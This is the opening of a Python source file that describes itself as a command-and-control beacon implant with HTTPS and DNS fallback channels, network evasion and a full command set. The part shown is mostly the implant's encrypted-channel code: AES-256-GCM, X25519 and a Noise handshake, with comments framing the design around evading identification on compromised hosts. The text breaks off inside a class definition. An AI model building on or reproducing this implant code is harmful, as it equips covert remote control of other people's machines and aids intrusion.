#!/usr/bin/env python3
"""
C2 beacon with HTTPS primary and DNS fallback channels.
AES-GCM encrypted payloads, Venom-style network evasion,
full command set with result reporting.

Zero external dependencies — stdlib only.
"""

import base64
import ctypes
import ctypes.util
import errno
import hashlib
import hmac
import http.client as http_client
import io
import json
import logging
import math
import os
import platform
import random
import re
import shutil
import socket
import ssl
import stat
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import zipfile
import urllib.request
from pathlib import Path
from typing import Callable, Dict, Iterable, List, Optional, Tuple

logger = logging.getLogger("raccoon.c2")

_SYSFS_NET = "/sys/class/net"
_PROC_NET_ROUTE = "/proc/net/route"
_MONITOR_DRIVERS = ("88XXau", "rtl8812au", "8812au")

KEY_GENERATOR = ('python3 -c "import os,base64; '
                 'print(base64.b64encode(os.urandom(32)).decode())"')


def decode_key(value, field: str = "encryption_key") -> bytes:
    """The AES-256-GCM key in `value`, or a ValueError naming what is wrong.

    Shared by the beacon and the team server -- the two ends of the wire --
    and by the `test_add_agent` helper beside them, so the rule and the
    wording cannot drift between them. **Not by the launchers**, and that
    sentence used to say otherwise: `start_server.ps1` and
    `test_add_agent.ps1` are PowerShell and cannot import a Python
    function at all. They hand the key on without judging it, which is
    better than sharing this one -- the rule is applied once, where the
    key is actually used, and a launcher that grew its own length or
    base64 check would be the second copy the first version of this
    sentence was worried about while pointing at the wrong files.

    There is no derivation and no default: a key that both ends can compute
    from the callback URL is a key anyone who sees one message can compute.
    The messages name the field and the problem and never the value or any
    part of it, and are raised outside the except block so the decoder's
    own error cannot ride along in the chain.
    """
    text = value.strip() if isinstance(value, str) else ""
    problem = None
    key = b""
    if not text:
        problem = ("%s is required: there is no default key and none is "
                   "derived. Generate one with: %s" % (field, KEY_GENERATOR))
    else:
        try:
            key = base64.b64decode(text, validate=True)
        except ValueError:
            problem = ("%s is not valid base64. Generate a key with: %s"
                       % (field, KEY_GENERATOR))
        else:
            if len(key) != 32:
                problem = ("%s decodes to %d bytes; AES-256-GCM needs "
                           "exactly 32. Generate a key with: %s"
                           % (field, len(key), KEY_GENERATOR))
    if problem:
        raise ValueError(problem)
    return key


def beacon_key_problem(config) -> Optional[str]:
    """Why the implant config cannot supply the beacon's key, or None.

    Asked only where a Python beacon can be built: c2 and the fallback both
    enabled. A config that builds none needs no key, and demanding one would
    break it. Checked when the config is loaded so a bad key stops the
    process before the sniffer and cover are up, not after.
    """
    c2 = config.get("c2") if isinstance(config, dict) else None
    if not isinstance(c2, dict) or not c2.get("enabled"):
        return None
    fallback = c2.get("fallback")
    if not isinstance(fallback, dict) or not fallback.get("enabled"):
        return None
    try:
        decode_key(c2.get("encryption_key"), "c2.encryption_key")
    except ValueError as exc:
        return str(exc)
    return None


# ── Stdlib AES-256-GCM via OpenSSL ctypes ──

def _load_libcrypto():
    """Load OpenSSL libcrypto. Returns None if unavailable (macOS Library Validation)."""
    if platform.system() == "Darwin":
        brew_paths = [
            "/opt/homebrew/opt/openssl/lib/libcrypto.dylib",
            "/opt/homebrew/lib/libcrypto.dylib",
            "/usr/local/opt/openssl/lib/libcrypto.dylib",
            "/usr/local/lib/libcrypto.dylib",
            "/opt/local/lib/libcrypto.dylib",
        ]
        for p in brew_paths:
            if os.path.isfile(p):
                try:
                    return ctypes.CDLL(p)
                except OSError:
                    continue
    # `crypto` first, and it is not a typo: `find_library` adds the `lib`
    # prefix itself, so the POSIX name of this library is the bare stem and
    # `find_library("libcrypto")` looks for `liblibcrypto.so`. Without it
    # every candidate below is a Windows file stem, which is how a Debian
    # host with `libcrypto.so.3` in /usr/lib/<triplet>/ ended up on the
    # pure-Python cipher -- and therefore with a tunnel that refused to
    # start on this project's own target platform.
    for name in ("crypto", "libcrypto-3", "libcrypto-3-x64", "libcrypto-1_1",
                 "libcrypto-1_1-x64", "libcrypto"):
        path = ctypes.util.find_library(name)
        if path:
            try:
                return ctypes.CDLL(path)
            except OSError:
                continue
    ssl_path = getattr(ssl, "_ssl", None)
    if ssl_path and hasattr(ssl._ssl, "__file__"):
        d = os.path.dirname(ssl._ssl.__file__)
        for fn in os.listdir(d):
            if "libcrypto" in fn.lower() and fn.endswith((".dll", ".so", ".dylib")):
                try:
                    return ctypes.CDLL(os.path.join(d, fn))
                except OSError:
                    continue
    ssl_dir = os.path.dirname(ssl.__file__)
    parent = os.path.dirname(ssl_dir)
    for search_dir in (ssl_dir, parent, os.path.join(parent, "DLLs"),
                       os.path.join(sys.prefix, "DLLs"),
                       os.path.join(sys.prefix, "lib")):
        if not os.path.isdir(search_dir):
            continue
        for fn in os.listdir(search_dir):
            if "libcrypto" in fn.lower() and fn.endswith((".dll", ".so", ".dylib")):
                try:
                    return ctypes.CDLL(os.path.join(search_dir, fn))
                except OSError:
                    continue
    return None


# ── Pure-Python AES-256-GCM (stdlib only, no ctypes) ──
# Used as fallback when libcrypto is unavailable (macOS Library Validation).

def _xor(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def _ghash_mul(x: bytes, h: bytes) -> bytes:
    """GF(2^128) multiplication for GHASH."""
    xi = int.from_bytes(x, "big")
    hi = int.from_bytes(h, "big")
    zi = 0
    R = 0xE1000000000000000000000000000000
    for i in range(128):
        if (xi >> (127 - i)) & 1:
            zi ^= hi
        carry = hi & 1
        hi >>= 1
        if carry:
            hi ^= R
    return zi.to_bytes(16, "big")


def _ghash(h: bytes, aad: bytes, ct: bytes) -> bytes:
    """GHASH function per NIST SP 800-38D."""
    def _pad16(data):
        r = len(data) % 16
        return data + b"\x00" * (16 - r) if r else data

    data = _pad16(aad) + _pad16(ct)
    data += (len(aad) * 8).to_bytes(8, "big") + (len(ct) * 8).to_bytes(8, "big")

    y = b"\x00" * 16
    for i in range(0, len(data), 16):
        block = data[i:i + 16]
        y = _ghash_mul(_xor(y, block), h)
    return y




# ── Pure-Python AES-256 single-block implementation ──

_AES_SBOX = [
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16,
]

_AES_RCON = [0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36]


def _aes256_expand_key(key: bytes):
    """AES-256 key expansion → list of 15 round keys (each 16 bytes)."""
    w = list(struct.unpack(">8I", key))
    for i in range(8, 60):
        t = w[i - 1]
        if i % 8 == 0:
            t = ((t << 8) | (t >> 24)) & 0xFFFFFFFF
            t = ((_AES_SBOX[(t >> 24) & 0xFF] << 24) |
                 (_AES_SBOX[(t >> 16) & 0xFF] << 16) |
                 (_AES_SBOX[(t >> 8) & 0xFF] << 8) |
                 _AES_SBOX[t & 0xFF])
            t ^= _AES_RCON[i // 8 - 1] << 24
        elif i % 8 == 4:
            t = ((_AES_SBOX[(t >> 24) & 0xFF] << 24) |
                 (_AES_SBOX[(t >> 16) & 0xFF] << 16) |
                 (_AES_SBOX[(t >> 8) & 0xFF] << 8) |
                 _AES_SBOX[t & 0xFF])
        w.append(w[i - 8] ^ t)
    rks = []
    for r in range(15):
        rks.append(struct.pack(">4I", *w[r * 4:(r + 1) * 4]))
    return rks


def _aes256_block(key: bytes, block: bytes) -> bytes:
    """Encrypt a single 16-byte block with AES-256 (column-major state)."""
    rks = _aes256_expand_key(key)

    def xtime(a):
        return ((a << 1) ^ 0x1b) & 0xFF if a & 0x80 else (a << 1) & 0xFF

    # State is column-major: state[row][col] = block[col*4 + row]
    s = bytearray(_xor(block, rks[0]))

    for rnd in range(1, 14):
        # SubBytes
        s = bytearray(_AES_SBOX[b] for b in s)
        # ShiftRows (state[row*4+col] in our flat layout where index = col*4+row)
        # row 1: shift left 1
        s[1], s[5], s[9], s[13] = s[5], s[9], s[13], s[1]
        # row 2: shift left 2
        s[2], s[6], s[10], s[14] = s[10], s[14], s[2], s[6]
        # row 3: shift left 3
        s[3], s[7], s[11], s[15] = s[15], s[3], s[7], s[11]
        # MixColumns (operate on each column: indices col*4 .. col*4+3)
        t = bytearray(16)
        for col in range(4):
            i = col * 4
            a0, a1, a2, a3 = s[i], s[i+1], s[i+2], s[i+3]
            t[i]   = xtime(a0) ^ xtime(a1) ^ a1 ^ a2 ^ a3
            t[i+1] = a0 ^ xtime(a1) ^ xtime(a2) ^ a2 ^ a3
            t[i+2] = a0 ^ a1 ^ xtime(a2) ^ xtime(a3) ^ a3
            t[i+3] = xtime(a0) ^ a0 ^ a1 ^ a2 ^ xtime(a3)
        s = bytearray(_xor(bytes(t), rks[rnd]))

    # Final round (no MixColumns)
    s = bytearray(_AES_SBOX[b] for b in s)
    s[1], s[5], s[9], s[13] = s[5], s[9], s[13], s[1]
    s[2], s[6], s[10], s[14] = s[10], s[14], s[2], s[6]
    s[3], s[7], s[11], s[15] = s[15], s[3], s[7], s[11]
    return bytes(_xor(bytes(s), rks[14]))


def _aes_ctr_encrypt(key: bytes, nonce: bytes, data: bytes) -> bytes:
    """AES-256-CTR encryption (GCM uses CTR internally)."""
    out = bytearray()
    # GCM uses a 12-byte nonce + 4-byte big-endian counter starting at 2
    counter = 2
    for i in range(0, len(data), 16):
        cb = nonce + struct.pack(">I", counter)
        ks_block = _aes256_block(key, cb)
        chunk = data[i:i + 16]
        out.extend(_xor(chunk, ks_block[:len(chunk)]))
        counter += 1
    return bytes(out)


def _pure_aes_gcm_encrypt(key: bytes, nonce: bytes, plaintext: bytes,
                          aad: bytes = b"") -> bytes:
    """Pure-Python AES-256-GCM encrypt. Returns ciphertext + 16-byte tag."""
    # H = AES(key, 0^128)
    h = _aes256_block(key, b"\x00" * 16)
    # Encrypt with CTR (counter starts at 2)
    ct = _aes_ctr_encrypt(key, nonce, plaintext)
    # GHASH
    ghash_val = _ghash(h, aad, ct)
    # Tag = GHASH XOR AES(key, nonce||0^31||1)
    j0 = nonce + b"\x00\x00\x00\x01"
    e_j0 = _aes256_block(key, j0)
    tag = _xor(ghash_val, e_j0)
    return ct + tag


def _pure_aes_gcm_decrypt(key: bytes, nonce: bytes, ciphertext_with_tag: bytes,
                          aad: bytes = b"") -> bytes:
    """Pure-Python AES-256-GCM decrypt. Raises ValueError on auth failure."""
    if len(ciphertext_with_tag) < 16:
        raise ValueError("Ciphertext too short")
    ct = ciphertext_with_tag[:-16]
    tag = ciphertext_with_tag[-16:]
    # H = AES(key, 0^128)
    h = _aes256_block(key, b"\x00" * 16)
    # Verify tag
    ghash_val = _ghash(h, aad, ct)
    j0 = nonce + b"\x00\x00\x00\x01"
    e_j0 = _aes256_block(key, j0)
    expected_tag = _xor(ghash_val, e_j0)
    if tag != expected_tag:
        raise ValueError("GCM authentication failed — wrong key or corrupted data")
    # Decrypt
    return _aes_ctr_encrypt(key, nonce, ct)


# ── Load libcrypto or fall back to pure-Python ──

_crypto = _load_libcrypto()
_USE_PURE_PYTHON_AES = _crypto is None

if not _USE_PURE_PYTHON_AES:
    _crypto.EVP_CIPHER_CTX_new.restype = ctypes.c_void_p
    _crypto.EVP_CIPHER_CTX_free.argtypes = [ctypes.c_void_p]
    _crypto.EVP_aes_256_gcm.restype = ctypes.c_void_p
    _crypto.EVP_EncryptInit_ex.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
        ctypes.c_char_p, ctypes.c_char_p,
    ]
    _crypto.EVP_EncryptInit_ex.restype = ctypes.c_int
    _crypto.EVP_DecryptInit_ex.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p, ctypes.c_void_p,
        ctypes.c_char_p, ctypes.c_char_p,
    ]
    _crypto.EVP_DecryptInit_ex.restype = ctypes.c_int
    _crypto.EVP_EncryptUpdate.argtypes = [
        ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_int),
        ctypes.c_char_p, ctypes.c_int,
    ]
    _crypto.EVP_EncryptUpdate.restype = ctypes.c_int
    _crypto.EVP_DecryptUpdate.argtypes = [
        ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_int),
        ctypes.c_char_p, ctypes.c_int,
    ]
    _crypto.EVP_DecryptUpdate.restype = ctypes.c_int
    _crypto.EVP_EncryptFinal_ex.argtypes = [
        ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_int),
    ]
    _crypto.EVP_EncryptFinal_ex.restype = ctypes.c_int
    _crypto.EVP_DecryptFinal_ex.argtypes = [
        ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_int),
    ]
    _crypto.EVP_DecryptFinal_ex.restype = ctypes.c_int
    _crypto.EVP_CIPHER_CTX_ctrl.argtypes = [
        ctypes.c_void_p, ctypes.c_int, ctypes.c_int, ctypes.c_char_p,
    ]
    _crypto.EVP_CIPHER_CTX_ctrl.restype = ctypes.c_int

EVP_CTRL_GCM_SET_IVLEN = 0x9
EVP_CTRL_GCM_GET_TAG = 0x10
EVP_CTRL_GCM_SET_TAG = 0x11
GCM_TAG_LEN = 16


def _aes_gcm_encrypt(key: bytes, nonce: bytes, plaintext: bytes,
                     aad: bytes = b"") -> bytes:
    """AES-256-GCM. Returns ciphertext with the 16-byte tag appended.

    `aad` is authenticated but not encrypted. It defaults to empty, which
    is what the beacon's own channels use; the Noise handshake below needs
    it, because Noise authenticates each handshake payload against the
    running handshake hash.
    """
    if _USE_PURE_PYTHON_AES:
        return _pure_aes_gcm_encrypt(key, nonce, plaintext, aad)
    ctx = _crypto.EVP_CIPHER_CTX_new()
    if not ctx:
        raise RuntimeError("EVP_CIPHER_CTX_new failed")
    try:
        cipher = _crypto.EVP_aes_256_gcm()
        if _crypto.EVP_EncryptInit_ex(ctx, cipher, None, None, None) != 1:
            raise RuntimeError("EncryptInit_ex (cipher) failed")
        if _crypto.EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, len(nonce), None) != 1:
            raise RuntimeError("Set IV length failed")
        if _crypto.EVP_EncryptInit_ex(ctx, None, None, key, nonce) != 1:
            raise RuntimeError("EncryptInit_ex (key/iv) failed")

        outlen = ctypes.c_int(0)
        # AAD goes in with a NULL output buffer, before any plaintext.
        if aad and _crypto.EVP_EncryptUpdate(
                ctx, None, ctypes.byref(outlen), aad, len(aad)) != 1:
            raise RuntimeError("EncryptUpdate (aad) failed")
        out = ctypes.create_string_buffer(len(plaintext) + 16)
        if _crypto.EVP_EncryptUpdate(ctx, out, ctypes.byref(outlen), plaintext, len(plaintext)) != 1:
            raise RuntimeError("EncryptUpdate failed")
        ct_len = outlen.value

        final_buf = ctypes.create_string_buffer(16)
        final_len = ctypes.c_int(0)
        if _crypto.EVP_EncryptFinal_ex(ctx, final_buf, ctypes.byref(final_len)) != 1:
            raise RuntimeError("EncryptFinal_ex failed")
        ct_len += final_len.value

        tag = ctypes.create_string_buffer(GCM_TAG_LEN)
        if _crypto.EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_GET_TAG, GCM_TAG_LEN, tag) != 1:
            raise RuntimeError("Get tag failed")

        return out.raw[:ct_len] + tag.raw
    finally:
        _crypto.EVP_CIPHER_CTX_free(ctx)


def _aes_gcm_decrypt(key: bytes, nonce: bytes, ciphertext_with_tag: bytes,
                     aad: bytes = b"") -> bytes:
    """The inverse of `_aes_gcm_encrypt`. Raises ValueError if the tag,
    the key, the nonce or `aad` does not match what was encrypted.
    """
    if _USE_PURE_PYTHON_AES:
        return _pure_aes_gcm_decrypt(key, nonce, ciphertext_with_tag, aad)
    if len(ciphertext_with_tag) < GCM_TAG_LEN:
        raise ValueError("Ciphertext too short")
    ct = ciphertext_with_tag[:-GCM_TAG_LEN]
    tag = ciphertext_with_tag[-GCM_TAG_LEN:]

    ctx = _crypto.EVP_CIPHER_CTX_new()
    if not ctx:
        raise RuntimeError("EVP_CIPHER_CTX_new failed")
    try:
        cipher = _crypto.EVP_aes_256_gcm()
        if _crypto.EVP_DecryptInit_ex(ctx, cipher, None, None, None) != 1:
            raise RuntimeError("DecryptInit_ex (cipher) failed")
        if _crypto.EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN, len(nonce), None) != 1:
            raise RuntimeError("Set IV length failed")
        if _crypto.EVP_DecryptInit_ex(ctx, None, None, key, nonce) != 1:
            raise RuntimeError("DecryptInit_ex (key/iv) failed")

        outlen = ctypes.c_int(0)
        if aad and _crypto.EVP_DecryptUpdate(
                ctx, None, ctypes.byref(outlen), aad, len(aad)) != 1:
            raise RuntimeError("DecryptUpdate (aad) failed")
        out = ctypes.create_string_buffer(len(ct) + 16)
        if _crypto.EVP_DecryptUpdate(ctx, out, ctypes.byref(outlen), ct, len(ct)) != 1:
            raise RuntimeError("DecryptUpdate failed")
        pt_len = outlen.value

        tag_buf = ctypes.create_string_buffer(tag)
        if _crypto.EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_TAG, GCM_TAG_LEN, tag_buf) != 1:
            raise RuntimeError("Set tag failed")

        final_buf = ctypes.create_string_buffer(16)
        final_len = ctypes.c_int(0)
        if _crypto.EVP_DecryptFinal_ex(ctx, final_buf, ctypes.byref(final_len)) != 1:
            raise ValueError("GCM authentication failed — wrong key or corrupted data")
        pt_len += final_len.value

        return out.raw[:pt_len]
    finally:
        _crypto.EVP_CIPHER_CTX_free(ctx)


# ── X25519 key agreement via OpenSSL ctypes ──

_X25519_KEY_LEN = 32
# obj_mac.h. X25519 has no EVP_PKEY_CTX_new_id of its own: the raw-key
# constructors take the NID directly.
_NID_X25519 = 1034
# RFC 7748 §4.1: u = 9. A public key is the private scalar applied to it,
# so the keypair needs no separate OpenSSL code path.
_X25519_BASEPOINT = b"\x09" + b"\x00" * 31

# The raw-key API arrived in OpenSSL 1.1.1. An older libcrypto loads and
# serves AES-256-GCM perfectly well, so this flag is its own measurement
# and not a copy of _USE_PURE_PYTHON_AES -- and it is read at call time,
# so a test can force either backend.
_USE_PURE_PYTHON_X25519 = (
    _crypto is None
    or not hasattr(_crypto, "EVP_PKEY_new_raw_private_key")
    or not hasattr(_crypto, "EVP_PKEY_derive"))

if not _USE_PURE_PYTHON_X25519:
    _crypto.EVP_PKEY_new_raw_private_key.argtypes = [
        ctypes.c_int, ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t,
    ]
    _crypto.EVP_PKEY_new_raw_private_key.restype = ctypes.c_void_p
    _crypto.EVP_PKEY_new_raw_public_key.argtypes = [
        ctypes.c_int, ctypes.c_void_p, ctypes.c_char_p, ctypes.c_size_t,
    ]
    _crypto.EVP_PKEY_new_raw_public_key.restype = ctypes.c_void_p
    _crypto.EVP_PKEY_free.argtypes = [ctypes.c_void_p]
    _crypto.EVP_PKEY_CTX_new.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    _crypto.EVP_PKEY_CTX_new.restype = ctypes.c_void_p
    _crypto.EVP_PKEY_CTX_free.argtypes = [ctypes.c_void_p]
    _crypto.EVP_PKEY_derive_init.argtypes = [ctypes.c_void_p]
    _crypto.EVP_PKEY_derive_init.restype = ctypes.c_int
    _crypto.EVP_PKEY_derive_set_peer.argtypes = [
        ctypes.c_void_p, ctypes.c_void_p,
    ]
    _crypto.EVP_PKEY_derive_set_peer.restype = ctypes.c_int
    _crypto.EVP_PKEY_derive.argtypes = [
        ctypes.c_void_p, ctypes.c_char_p, ctypes.POINTER(ctypes.c_size_t),
    ]
    _crypto.EVP_PKEY_derive.restype = ctypes.c_int


# ── Pure-Python X25519 (stdlib only, no ctypes) ──
# Used as fallback when libcrypto is unavailable or predates the raw-key
# API. Not constant-time -- the conditional swap below is a Python `if`,
# as the pure AES above is also not constant-time. Both are a fallback
# for a host that denies us libcrypto, not a claim of side-channel
# resistance; the key is ephemeral and used for one handshake.

_X25519_P = 2 ** 255 - 19
_X25519_A24 = 121665


def _x25519_clamp(scalar: bytes) -> int:
    """The scalar as RFC 7748 §5 decodes it: low three bits and the top
    bit cleared, bit 254 set. Clearing the low bits confines the result to
    the prime-order subgroup; setting bit 254 fixes the ladder's length.
    """
    k = bytearray(scalar)
    k[0] &= 248
    k[31] &= 127
    k[31] |= 64
    return int.from_bytes(k, "little")


def _pure_x25519(private: bytes, peer_public: bytes) -> bytes:
    """Pure-Python X25519. The RFC 7748 §5 Montgomery ladder verbatim.

    255 iterations from bit 254 down, each a conditional swap followed by
    one differential add-and-double, then a single inversion by Fermat's
    little theorem. The top bit of the u-coordinate is masked off before
    use, which RFC 7748 §5 requires of every receiver.
    """
    p = _X25519_P
    k = _x25519_clamp(private)
    x1 = int.from_bytes(peer_public, "little") & ((1 << 255) - 1)
    x2, z2, x3, z3, swap = 1, 0, x1, 1, 0
    for t in range(254, -1, -1):
        k_t = (k >> t) & 1
        swap ^= k_t
        if swap:
            x2, x3 = x3, x2
            z2, z3 = z3, z2
        swap = k_t
        a = (x2 + z2) % p
        aa = (a * a) % p
        b = (x2 - z2) % p
        bb = (b * b) % p
        e = (aa - bb) % p
        c = (x3 + z3) % p
        d = (x3 - z3) % p
        da = (d * a) % p
        cb = (c * b) % p
        x3 = pow(da + cb, 2, p)
        z3 = (x1 * pow(da - cb, 2, p)) % p
        x2 = (aa * bb) % p
        z2 = (e * (aa + _X25519_A24 * e)) % p
    if swap:
        x2, x3 = x3, x2
        z2, z3 = z3, z2
    shared = (x2 * pow(z2, p - 2, p)) % p
    return shared.to_bytes(_X25519_KEY_LEN, "little")


def _x25519_keypair() -> Tuple[bytes, bytes]:
    """A fresh (private, public) X25519 keypair, 32 bytes each.

    The private key is 32 random bytes as RFC 7748 §6.1 specifies;
    clamping happens inside the scalar multiplication, so there is nothing
    to normalise here. The public key is derived through whichever backend
    is active, which keeps a keypair from one backend usable by the other.
    """
    private = os.urandom(_X25519_KEY_LEN)
    return private, _x25519(private, _X25519_BASEPOINT)


def _x25519(private: bytes, peer_public: bytes) -> bytes:
    """The 32-byte X25519 shared secret for `private` and `peer_public`.

    Both arguments must be exactly 32 bytes: a short or long key is a
    framing bug upstream, and the ladder would otherwise reinterpret it
    and return a secret the far end cannot reach. An all-zero result means
    the peer sent a low-order point, which yields a shared secret an
    attacker already knows; OpenSSL refuses to derive one and so does the
    pure path, so the two backends agree on the rejection too.
    """
    if len(private) != _X25519_KEY_LEN:
        raise ValueError("X25519 private key is %d bytes; it must be "
                         "exactly %d" % (len(private), _X25519_KEY_LEN))
    if len(peer_public) != _X25519_KEY_LEN:
        raise ValueError("X25519 peer public key is %d bytes; it must be "
                         "exactly %d" % (len(peer_public), _X25519_KEY_LEN))

    if _USE_PURE_PYTHON_X25519:
        shared = _pure_x25519(private, peer_public)
        if shared == b"\x00" * _X25519_KEY_LEN:
            raise ValueError("X25519 derivation failed — peer public key "
                             "is a low-order point")
        return shared

    pkey = _crypto.EVP_PKEY_new_raw_private_key(
        _NID_X25519, None, private, len(private))
    if not pkey:
        raise RuntimeError("EVP_PKEY_new_raw_private_key failed")
    peer = None
    ctx = None
    try:
        peer = _crypto.EVP_PKEY_new_raw_public_key(
            _NID_X25519, None, peer_public, len(peer_public))
        if not peer:
            raise RuntimeError("EVP_PKEY_new_raw_public_key failed")
        ctx = _crypto.EVP_PKEY_CTX_new(pkey, None)
        if not ctx:
            raise RuntimeError("EVP_PKEY_CTX_new failed")
        if _crypto.EVP_PKEY_derive_init(ctx) != 1:
            raise RuntimeError("EVP_PKEY_derive_init failed")
        if _crypto.EVP_PKEY_derive_set_peer(ctx, peer) != 1:
            raise RuntimeError("EVP_PKEY_derive_set_peer failed")
        outlen = ctypes.c_size_t(_X25519_KEY_LEN)
        out = ctypes.create_string_buffer(_X25519_KEY_LEN)
        if _crypto.EVP_PKEY_derive(ctx, out, ctypes.byref(outlen)) != 1:
            raise ValueError("X25519 derivation failed — peer public key "
                             "is a low-order point")
        return out.raw[:outlen.value]
    finally:
        if ctx:
            _crypto.EVP_PKEY_CTX_free(ctx)
        if peer:
            _crypto.EVP_PKEY_free(peer)
        _crypto.EVP_PKEY_free(pkey)


# ── HKDF, Noise's flavour ──

def _hkdf(chaining_key: bytes, input_material: bytes,
          num_outputs: int) -> Tuple[bytes, ...]:
    """Noise §4.3 HKDF: `num_outputs` 32-byte keys from a chaining key.

    This is RFC 5869 with the arguments Noise names and no `info`: the
    chaining key is the salt, so `temp_key = HMAC(chaining_key, ikm)` is
    RFC 5869's extract step, and each output is the expand step's next
    block, `HMAC(temp_key, previous || i)`. Signature follows Noise rather
    than RFC 5869 because the handshake state is what calls it -- with two
    outputs after a DH, three when it also needs a handshake hash.
    """
    if num_outputs not in (2, 3):
        raise ValueError("HKDF produces two or three outputs, not %r"
                         % (num_outputs,))
    temp_key = hmac.new(chaining_key, input_material, hashlib.sha256).digest()
    outputs = []
    previous = b""
    for i in range(1, num_outputs + 1):
        previous = hmac.new(temp_key, previous + bytes([i]),
                            hashlib.sha256).digest()
        outputs.append(previous)
    return tuple(outputs)


# ── Noise_NKpsk0_25519_AESGCM_SHA256 ──
#
# The Noise Protocol Framework, revision 34, for one pattern and one
# cipher suite. `NK` means the responder's static public key is known to
# the initiator in advance, as a pre-message, and the initiator has no
# static key of its own -- which is what an implant wants: nothing in the
# artifact identifies the build to a server it has not yet reached, and
# nothing in the artifact lets a second implant impersonate the server.
# `psk0` mixes a 32-byte pre-shared key in as the first token of the
# first message, so an unauthenticated peer cannot produce a message the
# responder will answer, and the responder has nothing to say to one.
#
#   NKpsk0:
#     <- s
#     ...
#     -> psk, e, es
#     <- e, ee
#
# Transport messages are capped at 65535 bytes including the 16-byte tag,
# because the framing above this carries a `>H` length prefix.

_NOISE_KEY_LEN = 32
# Noise §5.1: the counter must never reach 2**64-1.
_NOISE_MAX_NONCE = 2 ** 64 - 1

_NOISE_START = "start"
_NOISE_SENT_MESSAGE_ONE = "sent message 1"
_NOISE_READ_MESSAGE_ONE = "read message 1"
_NOISE_TRANSPORT = "transport"
_NOISE_FAILED = "failed"


def _noise_32_bytes(value, what: str) -> bytes:
    """`value` as 32 bytes, or a ValueError naming `what` and the length.

    Never names the value: every caller passes key material. Noise fixes
    every key in this suite at 32 bytes, and HKDF would happily accept a
    short one and produce a handshake that completed -- which is the worst
    outcome available for a secret, so the length is checked where it
    enters rather than where it fails.
    """
    if not isinstance(value, (bytes, bytearray)):
        raise ValueError("%s must be 32 bytes, not %s"
                         % (what, type(value).__name__))
    if len(value) != _NOISE_KEY_LEN:
        raise ValueError("%s is %d bytes; it must be exactly %d"
                         % (what, len(value), _NOISE_KEY_LEN))
    return bytes(value)


class _CipherState:
    """Noise §5.1 CipherState: one key and one 64-bit message counter.

    AESGCM's nonce is 32 bits of zeroes followed by the counter
    big-endian (Noise §12.3), so the counter is the whole of the replay
    protection: there is no window and no reordering, which is what a
    stream on top of TCP wants. A failed decryption does not advance it,
    so a tampered or duplicated frame cannot desynchronise the honest
    ones -- though Noise §5.1 requires the session be abandoned anyway.
    """

    def __init__(self, key: bytes):
        self._key = key
        self._nonce = 0

    def _current_nonce(self) -> bytes:
        if self._nonce >= _NOISE_MAX_NONCE:
            raise ValueError(
                "Noise cipher state is exhausted: the nonce reached "
                "2**64-1, and reusing one under the same key would void "
                "the cipher")
        return b"\x00" * 4 + struct.pack(">Q", self._nonce)

    def encrypt_with_ad(self, ad: bytes, plaintext: bytes) -> bytes:
        out = _aes_gcm_encrypt(self._key, self._current_nonce(), plaintext,
                               ad)
        self._nonce += 1
        return out

    def decrypt_with_ad(self, ad: bytes, ciphertext: bytes) -> bytes:
        out = _aes_gcm_decrypt(self._key, self._current_nonce(), ciphertext,
                               ad)
        self._nonce += 1
        return out


class _SymmetricState:
